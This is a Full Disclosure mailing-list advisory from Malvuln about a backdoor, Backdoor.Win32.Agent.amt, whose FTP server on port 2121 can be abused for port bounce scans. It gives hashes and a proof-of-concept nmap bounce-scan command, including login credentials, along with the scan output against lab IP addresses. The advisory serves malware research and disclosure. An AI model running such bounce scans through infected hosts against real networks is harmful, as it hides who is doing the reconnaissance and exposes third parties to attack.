---
title: Backdoor.Win32.Agent.amt / Port Bounce Scan
url: https://seclists.org/fulldisclosure/2026/Dec/22
source: Full Disclosure
date: 2026-12-15
fetch_date: 2026-12-16T13:05:46.759782
---

# Backdoor.Win32.Agent.amt / Port Bounce Scan

[![](/shared/images/nst-icons.svg#menu)](#menu)
![](/shared/images/nst-icons.svg#close)
[![Home page logo](/images/sitelogo.png)](/)

[Nmap.org](https://nmap.org/)
[Npcap.com](https://npcap.com/)
[Seclists.org](https://seclists.org/)
[Sectools.org](https://sectools.org)
[Insecure.org](https://insecure.org/)

![](/shared/images/nst-icons.svg#search)

[![fulldisclosure logo](/images/fulldisclosure-logo.png)](/fulldisclosure/)

## [Full Disclosure](/fulldisclosure/) mailing list archives

[![Previous](/images/left-icon-16x16.png)](21)
[By Date](date.html#22)
[![Next](/images/right-icon-16x16.png)](23)

[![Previous](/images/left-icon-16x16.png)](25)
[By Thread](index.html#22)
[![Next](/images/right-icon-16x16.png)](23)

![](/shared/images/nst-icons.svg#search)

# Backdoor.Win32.Agent.amt / Port Bounce Scan

---

*From*: malvuln <malvuln13 () gmail com>
*Date*: Mon, 14 Dec 2026 17:13:11 -0500

---

```
Discovery / credits: Malvuln (John Page aka hyp3rlinx) (c) 2026
Original source:
https://malvuln.com/advisory/2a442d3da88f721a786ff33179c664b7_B.txt
Malvuln Intelligence Feed: https://intel.malvuln.com/
Contact: malvuln13 () gmail com
Media: x.com/malvuln

Threat: Backdoor.Win32.Agent.amt
Vulnerability: Port bounce Scan
Description: The malware runs an FTP server on TCP port 2121.
Third-party adversaries who successfully logon can abuse the backdoor
FTP server as a man-in-the-middle machine allowing PORT Command bounce
scan attacks using Nmap. This vulnerability allows remote attackers to
abuse your system and discreetly conduct network port scanning.
Victims will then think these scans are originating from the infected
system running the afflicted malware FTP Server and not you.

Family: Agent
Type: PE32
Attack-pattern TTP: Network Service Discovery (T1046) (Discovery)
MD5: 2a442d3da88f721a786ff33179c664b7
SHA256: 6585933df4992092b135cc84d9d7eb0c07e0f33e1131c6b082a399b4c7a23418
Vuln ID: MVID-2026-0706
Disclosure: 12/14/2026

Exploit/PoC:
nmap -n -Pn -b malvuln:13@192.168.18.125:2121 192.168.18.128 -p21,22,23 -v
Starting Nmap 7.80 ( https://nmap.org ) at 2024-02-16 21:50 Pacific
Standard Time
Resolved FTP bounce attack proxy to 192.168.18.125 (192.168.18.125).
Attempting connection to ftp://malvuln:13@192.168.18.125:2121
Connected:220 Welcome To mybr Ftp!
Login credentials accepted by FTP server!
Initiating Bounce Scan at 21:50
Discovered open port 21/tcp on 192.168.18.128
Completed Bounce Scan at 21:50, 2.17s elapsed (3 total ports)
Nmap scan report for 192.168.18.128
Host is up.

PORT   STATE  SERVICE
21/tcp open   ftp
22/tcp closed ssh
23/tcp closed telnet

Disclaimer: The information contained within this advisory is supplied
"as-is" with no warranties or guarantees of fitness of use or
otherwise. Permission is hereby granted for the redistribution of this
advisory, provided that it is not altered except by reformatting it,
and that due credit is given. Permission is explicitly given for
insertion in vulnerability databases and similar, provided that due
credit is given to the author. The author is not responsible for any
misuse of the information contained herein and accepts no
responsibility for any damage caused by the use or misuse of this
information. The author prohibits any malicious use of security
related information or exploits by the author or elsewhere. Do not
attempt to download Malware samples. The author of this website takes
no responsibility for any kind of damages occurring from improper
Malware handling or the downloading of ANY Malware mentioned on this
website or elsewhere. All content Copyright (c) Malvuln.com (TM).

malvuln
_______________________________________________
Sent through the Full Disclosure mailing list
https://nmap.org/mailman/listinfo/fulldisclosure
Web Archives & RSS: https://seclists.org/fulldisclosure/
```

---

[![Previous](/images/left-icon-16x16.png)](21)
[By Date](date.html#22)
[![Next](/images/right-icon-16x16.png)](23)

[![Previous](/images/left-icon-16x16.png)](25)
[By Thread](index.html#22)
[![Next](/images/right-icon-16x16.png)](23)

### Current thread:

* **Backdoor.Win32.Agent.amt / Port Bounce Scan** *malvuln (Dec 15)*

![](/shared/images/nst-icons.svg#search)

## [Nmap Security Scanner](https://nmap.org/)

* [Ref Guide](https://nmap.org/book/man.html)* [Install Guide](https://nmap.org/book/install.html)* [Docs](https://nmap.org/docs.html)* [Download](https://nmap.org/download.html)* [Nmap OEM](https://nmap.org/oem/)

## [Npcap packet capture](https://npcap.com/)

* [User's Guide](https://npcap.com/guide/)* [API docs](https://npcap.com/guide/npcap-devguide.html#npcap-api)* [Download](https://npcap.com/#download)* [Npcap OEM](https://npcap.com/oem/)

## [Security Lists](https://seclists.org/)

* [Nmap Announce](https://seclists.org/nmap-announce/)* [Nmap Dev](https://seclists.org/nmap-dev/)* [Full Disclosure](https://seclists.org/fulldisclosure/)* [Open Source Security](https://seclists.org/oss-sec/)* [BreachExchange](https://seclists.org/dataloss/)

## [Security Tools](https://sectools.org)

* [Vuln scanners](https://sectools.org/tag/vuln-scanners/)* [Password audit](https://sectools.org/tag/pass-audit/)* [Web scanners](https://sectools.org/tag/web-scanners/)* [Wireless](https://sectools.org/tag/wireless/)* [Exploitation](https://sectools.org/tag/sploits/)

## [About](https://insecure.org/)

* [About/Contact](https://insecure.org/fyodor/)* [Privacy](https://insecure.org/privacy.html)* [Advertising](https://insecure.org/advertising.html)* [Nmap Public Source License](https://nmap.org/npsl/)

[![](/shared/images/nst-icons.svg#twitter)](https://twitter.com/nmap "Visit us on Twitter")
[![](/shared/images/nst-icons.svg#facebook)](https://facebook.com/nmap "Visit us on Facebook")
[![](/shared/images/nst-icons.svg#github)](https://github.com/nmap/ "Visit us on Github")
[![](/shared/images/nst-icons.svg#reddit)](https://reddit.com/r/nmap/ "Discuss Nmap on Reddit")